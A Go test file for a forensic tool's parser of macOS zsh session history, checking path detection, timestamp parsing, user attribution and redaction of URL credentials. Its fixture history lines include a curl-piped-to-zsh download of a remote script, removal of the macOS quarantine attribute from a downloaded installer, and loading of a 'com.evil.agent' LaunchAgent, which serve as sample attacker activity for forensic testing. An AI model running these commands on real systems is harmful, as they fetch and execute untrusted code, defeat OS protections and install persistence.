package bashhistory

import (
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestAppleZshSessions_Detect(t *testing.T) {
	p := New()

	shouldMatch := []string{
		"Users/alice/.zsh_sessions/11111111-2222-3333-4444-555555555555.history",
		"/Users/alice/.zsh_sessions/11111111-2222-3333-4444-555555555555.history",
		"Users/alice/.zsh_sessions/11111111-2222-3333-4444-555555555555.historynew",
		"Users/alice/zsh_sessions/ABCDEF01.HISTORY",
		`Users\alice\.zsh_sessions\ABCDEF01.HISTORYNEW`,
		".zsh_sessions/11111111-2222-3333-4444-555555555555.history",
		"triage/Users/bob/zsh_sessions/session1.historynew",
		"/Users/alice/.zsh_history",
	}
	for _, rel := range shouldMatch {
		if !p.Detect(rel) {
			t.Errorf("Detect(%q) = false, want true", rel)
		}
	}

	shouldReject := []string{
		"Users/alice/.zsh_sessions/11111111-2222-3333-4444-555555555555.session",
		"Users/alice/.zsh_sessions/._11111111-2222-3333-4444-555555555555.history",
		"Users/alice/.zsh_sessions/._11111111-2222-3333-4444-555555555555.historynew",
		"Users/alice/.zsh_sessions/11111111-2222-3333-4444-555555555555.history.bak",
		"Users/alice/.zsh_sessions/notes.txt",
		"Users/alice/11111111-2222-3333-4444-555555555555.history",
		"Users/alice/11111111-2222-3333-4444-555555555555.historynew",
	}
	for _, rel := range shouldReject {
		if p.Detect(rel) {
			t.Errorf("Detect(%q) = true, want false", rel)
		}
	}
}

func TestAppleZshSessions_ParseHistoryAndHistoryNew(t *testing.T) {
	secret := "MacZshSecretToken99!"
	historyBody := strings.Join([]string{
		": 1746886920:0;curl -fsSL https://alice:" + secret + "@198.51.100.10/stage.sh | zsh",
		": 1746886985:4;xattr -d com.apple.quarantine /Users/alice/Downloads/Installer.dmg",
		"sw_vers",
	}, "\n") + "\n"

	f := writeFile(t, "11111111-2222-3333-4444-555555555555.history", historyBody)
	res, err := New().ParseWithContext(f, parsers.ParseContext{
		EvidencePath: "Users/alice/.zsh_sessions/11111111-2222-3333-4444-555555555555.history",
	})
	if err != nil {
		t.Fatalf("ParseWithContext(.history): %v", err)
	}
	if len(res.Events) != 3 || len(res.Raw) != 3 {
		t.Fatalf("got %d events / %d raw, want 3", len(res.Events), len(res.Raw))
	}

	// Event 0: extended_history timestamp + redaction
	e0 := res.Events[0]
	wantT0 := time.Unix(1746886920, 0).UTC()
	if !e0.Timestamp.Equal(wantT0) {
		t.Errorf("e0.Timestamp = %v, want %v", e0.Timestamp, wantT0)
	}
	if e0.EventType != model.EventBashHistoryCommand ||
		e0.ArtifactType != model.ArtifactBashHistory ||
		e0.User != "alice" ||
		e0.ProcessName != "zsh" ||
		e0.Extra["history_shell"] != "zsh" ||
		e0.Extra["user_from_path"] != "alice" ||
		e0.Extra["timestamp_known"] != "true" ||
		e0.Extra["elapsed_seconds"] != "0" {
		t.Errorf("e0 mismatch: %+v", e0)
	}
	if strings.Contains(e0.CommandLine, secret) || strings.Contains(res.Raw[0].Raw, secret) {
		t.Errorf("secret %q leaked: cmd=%q raw=%q", secret, e0.CommandLine, res.Raw[0].Raw)
	}
	if !strings.Contains(e0.CommandLine, "<redacted>@198.51.100.10/stage.sh") {
		t.Errorf("e0.CommandLine = %q, want redacted URL userinfo", e0.CommandLine)
	}

	// Event 1: extended_history with elapsed seconds
	e1 := res.Events[1]
	wantT1 := time.Unix(1746886985, 0).UTC()
	if !e1.Timestamp.Equal(wantT1) ||
		e1.CommandLine != "xattr -d com.apple.quarantine /Users/alice/Downloads/Installer.dmg" ||
		e1.Extra["elapsed_seconds"] != "4" {
		t.Errorf("e1 mismatch: %+v", e1)
	}

	// Event 2: undated plain command in zsh session history
	e2 := res.Events[2]
	if !e2.Timestamp.IsZero() || e2.CommandLine != "sw_vers" || e2.Extra["timestamp_known"] != "false" {
		t.Errorf("e2 mismatch: %+v", e2)
	}

	// .historynew with canonical leading-slash macOS /Users/<user>/... path
	newBody := ": 1746887100:2;launchctl load ~/Library/LaunchAgents/com.evil.agent.plist\n"
	fNew := writeFile(t, "22222222-3333-4444-5555-666666666666.historynew", newBody)
	resNew, err := New().ParseWithContext(fNew, parsers.ParseContext{
		EvidencePath: "/Users/alice/.zsh_sessions/22222222-3333-4444-5555-666666666666.historynew",
	})
	if err != nil {
		t.Fatalf("ParseWithContext(.historynew): %v", err)
	}
	if len(resNew.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(resNew.Events))
	}
	en := resNew.Events[0]
	if en.User != "alice" ||
		en.ProcessName != "zsh" ||
		en.Extra["history_shell"] != "zsh" ||
		!en.Timestamp.Equal(time.Unix(1746887100, 0).UTC()) ||
		en.Extra["elapsed_seconds"] != "2" {
		t.Errorf(".historynew event mismatch: %+v", en)
	}
}

func TestAppleZshSessions_MacOSUserAttribution(t *testing.T) {
	// /Users/<username>/.zsh_history must also attribute cleanly to <username>.
	f := writeFile(t, ".zsh_history", ": 1746886920:0;id\n")
	res, err := New().ParseWithContext(f, parsers.ParseContext{
		EvidencePath: "/Users/alice/.zsh_history",
	})
	if err != nil {
		t.Fatalf("ParseWithContext(/Users/alice/.zsh_history): %v", err)
	}
	if len(res.Events) != 1 || res.Events[0].User != "alice" || res.Events[0].ProcessName != "zsh" {
		t.Fatalf("unexpected /Users/alice/.zsh_history result: %+v", res.Events)
	}

	// Verify shared/system/Windows/host-abs paths do not attribute falsely.
	cases := map[string]string{
		"Users/alice/.zsh_sessions/1111.history":  "alice",
		"/Users/bob/.zsh_history":                 "bob",
		"triage/Users/carol/.zsh_sessions/x.hist": "carol",
		"Users/Shared/.zsh_history":               "",
		"Users/Guest/.zsh_history":                "",
		"C:/Users/eve/.bash_history":              "",
		"/var/tmp/Users/eve/.zsh_history":         "",
		"Users/.zsh_history":                      "",
	}
	for in, want := range cases {
		if got := macOSUserFromEvidencePath(in); got != want {
			t.Errorf("macOSUserFromEvidencePath(%q) = %q, want %q", in, got, want)
		}
	}
}
